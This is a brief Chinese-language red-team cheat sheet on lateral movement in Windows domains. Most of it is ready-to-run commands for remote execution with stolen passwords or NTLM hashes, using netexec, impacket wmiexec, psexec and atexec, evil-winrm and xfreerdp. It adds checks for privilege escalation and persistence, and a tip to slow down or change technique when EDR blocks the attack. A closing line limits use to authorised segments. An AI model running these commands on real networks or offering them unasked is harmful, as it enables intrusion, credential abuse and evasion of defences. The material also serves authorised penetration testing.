# 横向移动

## 入口

先拿凭据，再选协议，最后验证落地。

## 命令

| 协议 | 命令 |
|---|---|
| SMB | `netexec smb TARGET -u USER -p PASS -x "whoami"` |
| WMI | `wmiexec.py DOMAIN/USER:PASS@TARGET "whoami"` |
| WinRM | `evil-winrm -i TARGET -u USER -p PASS` |
| PsExec | `psexec.py DOMAIN/USER:PASS@TARGET` |
| PtH | `netexec smb TARGET -u USER -H HASH` |
| SSH | `ssh USER@TARGET` |
| RDP | `xfreerdp /v:TARGET /u:USER /p:PASS` |

```bash
impacket-wmiexec DOMAIN/user:pass@HOST
impacket-psexec DOMAIN/user@HOST
impacket-atexec DOMAIN/user:pass@HOST whoami
```

## 判据

| 判据 | 通过标准 |
|---|---|
| 认证成功 | 返回命令输出 |
| 可提权 | `whoami /priv` 有 `SeImpersonate` |
| 可持久 | 计划任务或服务创建成功 |

命令回显即通；`whoami` 返回目标机身份。

## 产出

协议 + 命令 + 输出 + 落地路径。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 拒绝访问 | 凭据无权限 | 换账号 |
| 协议关闭 | 端口未开 | 换协议 |
| 被拦 | EDR | 降速或换手法 |

SMB 签名强制时 psexec 失败；EDR 拦服务创建；票据时间偏差超五分钟失效。

## 边界

只在授权网段内横向。不写持久化。
